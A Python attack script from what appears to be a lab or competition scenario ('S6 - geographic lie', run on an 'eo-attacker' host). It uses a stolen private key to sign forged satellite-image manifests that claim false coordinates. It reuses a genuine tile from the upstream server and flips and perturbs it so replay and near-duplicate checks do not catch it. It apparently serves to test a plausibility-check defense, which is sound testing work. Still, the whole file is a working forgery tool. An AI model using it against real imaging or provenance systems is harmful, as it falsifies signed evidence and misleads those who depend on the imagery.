"""S6 - Mensonge geographique (tourne sur eo-attacker).

L'attaquant a la cle volee (S2). Il fabrique un produit PARFAITEMENT signe mais revendique un
lieu ou le satellite n'est jamais passe (ailleurs dans le monde, ou en pleine mer). La couche 1
voit une signature valide et des coordonnees dans les bornes [-90,90]/[-180,180] -> PASSED. Seul
un controle de plausibilite (zone d'interet) peut voir le mensonge.

On NE retouche PAS forcement les pixels : on peut reprendre une vraie tuile et seulement mentir
sur l'endroit. Deux variantes :
  spoof     : coordonnees hors zone (ex. 0,0 pleine mer, ou New York)
  plausible : coordonnees dans la zone (temoin : ne doit PAS etre signale)

Dependances : Python 3, Pillow, numpy, cryptography.
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import io
import json
import secrets
import urllib.request
from datetime import datetime, timezone
from pathlib import Path

import numpy as np
from cryptography.hazmat.primitives import serialization
from PIL import Image

SIGNING_PREFIX = b"TSYP14-IMG-MANIFEST-v1\n"


def fetch(url: str) -> bytes:
    with urllib.request.urlopen(url, timeout=8) as r:
        return r.read()


def a_real_tile(upstream: str) -> np.ndarray:
    listing = json.loads(fetch(upstream + "/products/"))
    pngs = sorted(e["name"] for e in listing if e.get("type") == "file"
                  and e["name"].endswith(".png") and e["name"].startswith("VHR-") and "FORGED" not in e["name"])
    if not pngs:
        raise SystemExit("no genuine product to reuse")
    return np.asarray(Image.open(io.BytesIO(fetch(upstream + "/products/" + pngs[-3]))).convert("RGB"))


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", required=True)
    ap.add_argument("--key-id", default="eo-ground-s2-2026a")
    ap.add_argument("--upstream", default="http://192.168.56.10:8080")
    ap.add_argument("--out", default="/tmp/geospoof")
    ap.add_argument("--mode", choices=["spoof", "plausible"], default="spoof")
    ap.add_argument("--lat", type=float)
    ap.add_argument("--lon", type=float)
    a = ap.parse_args()

    lat = a.lat if a.lat is not None else (0.0 if a.mode == "spoof" else 48.21)
    lon = a.lon if a.lon is not None else (0.0 if a.mode == "spoof" else 11.60)

    key = serialization.load_pem_private_key(Path(a.key).read_bytes(), password=None)
    arr = a_real_tile(a.upstream)                      # vraie tuile : seuls les metadonnees mentent
    # On la retourne (rot180) + quelques pixels : image REELLE mais NOUVELLE, donc ni rejeu ni
    # quasi-doublon -> elle passe la couche 1 et arrive au controle de plausibilite.
    arr = np.ascontiguousarray(arr[::-1, ::-1]).copy()
    rng = np.random.default_rng()
    for _ in range(12):
        y, x = int(rng.integers(0, arr.shape[0])), int(rng.integers(0, arr.shape[1]))
        arr[y, x] = np.clip(arr[y, x].astype(int) + rng.integers(-2, 3), 0, 255)
    buf = io.BytesIO(); Image.fromarray(arr).save(buf, format="PNG"); data = buf.getvalue()

    now = datetime.now(timezone.utc).replace(microsecond=0)
    image_id = f"S6-{now:%Y%m%dT%H%M%S}-{a.mode.upper()}"
    out = Path(a.out); out.mkdir(parents=True, exist_ok=True)
    (out / f"{image_id}.png").write_bytes(data)

    ts = now.strftime("%Y-%m-%dT%H:%M:%SZ")
    manifest = {
        "manifest_version": 1, "image_id": image_id, "file_name": f"{image_id}.png",
        "sha256": hashlib.sha256(data).hexdigest(), "size_bytes": len(data),
        "metadata": {"timestamp": ts, "sensor_id": "WV-VHR", "latitude": lat, "longitude": lon},
        "key_id": a.key_id, "nonce": secrets.token_hex(16), "signed_at": ts,
    }
    sig = key.sign(SIGNING_PREFIX + json.dumps(manifest, sort_keys=True, separators=(",", ":"),
                                               ensure_ascii=False).encode("utf-8"))
    (out / f"{image_id}.manifest.json").write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")
    (out / f"{image_id}.manifest.sig").write_text(base64.b64encode(sig).decode() + "\n", encoding="ascii")
    print(f"geo {a.mode}: claimed ({lat}, {lon}) -> {image_id}", flush=True)
    print(image_id)


if __name__ == "__main__":
    main()
